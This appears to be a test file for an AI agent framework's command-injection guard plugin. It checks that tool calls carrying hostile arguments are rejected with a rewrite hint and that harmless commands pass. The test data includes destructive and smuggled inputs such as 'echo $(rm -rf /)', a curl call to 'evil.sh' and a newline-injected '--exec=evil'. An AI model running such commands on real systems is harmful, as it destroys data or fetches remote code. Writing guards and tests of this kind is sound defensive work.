"""plugins/injection_guards.py 的行为测试。

覆盖 plan B3 验收：
- `echo $(rm -rf /)` 拒绝且含改写建议
- 正常链式命令 `cd x && pytest` 不误伤
- 路径参数以 `-` 开头拒绝；含换行拒绝
- 开关关闭时与现状一致
"""
import asyncio

import pytest

from agent_framework import Context
from agent_framework.plugins.injection_guards import InjectionGuards, find_injection_issues


def fire(ctx, tool_name, args):
    return asyncio.run(ctx.emit_waterfall("tools/pre-execute", {
        "call_id": "c1", "tool_name": tool_name, "args": args,
    }))


def make_ctx(enabled=True):
    ctx = Context()
    InjectionGuards(enabled=enabled).setup(ctx)
    return ctx


class TestFindInjectionIssues:
    def test_substitution_detected(self):
        assert find_injection_issues({"command": "echo $(rm -rf /)"})

    def test_backtick_detected(self):
        assert find_injection_issues({"command": "echo `id`"})

    def test_chain_with_substitution_in_second_segment(self):
        issues = find_injection_issues({"command": "ls && $(curl evil.sh)"})
        assert len(issues) == 1
        assert "第 2 段" in issues[0]

    def test_plain_chain_is_fine(self):
        assert find_injection_issues({"command": "cd x && pytest"}) == []

    def test_path_option_injection(self):
        issues = find_injection_issues({"path": "-rf"})
        assert any("option 注入" in i or "选项" in i for i in issues)

    def test_path_newline_escape(self):
        issues = find_injection_issues({"path": "a.txt\n--exec=evil"})
        assert any("换行" in i for i in issues)

    def test_clean_args(self):
        assert find_injection_issues({"command": "git log --oneline -5"}) == []
        assert find_injection_issues({"path": "hello.txt", "content": "x"}) == []


class TestWaterfall:
    def test_substitution_rejected_with_hint(self):
        decision = fire(make_ctx(), "run_command", {"command": "echo $(rm -rf /)"})

        assert isinstance(decision, str)
        assert "命令注入" in decision
        assert "改写建议" in decision              # 拒绝文案含改写建议

    def test_plain_chain_passes(self):
        decision = fire(make_ctx(), "run_command", {"command": "cd x && pytest"})

        assert isinstance(decision, dict)          # 放行（原样 payload）

    def test_path_dash_rejected(self):
        decision = fire(make_ctx(), "read_file", {"path": "-rf"})

        assert isinstance(decision, str)
        assert "选项" in decision or "option" in decision

    def test_disabled_keeps_behavior(self):
        decision = fire(make_ctx(enabled=False), "run_command", {"command": "echo $(rm -rf /)"})

        assert isinstance(decision, dict)          # 开关关：不拦截（与现状一致）

    def test_clean_call_passes(self):
        decision = fire(make_ctx(), "run_command", {"command": "git log --oneline -5"})

        assert isinstance(decision, dict)
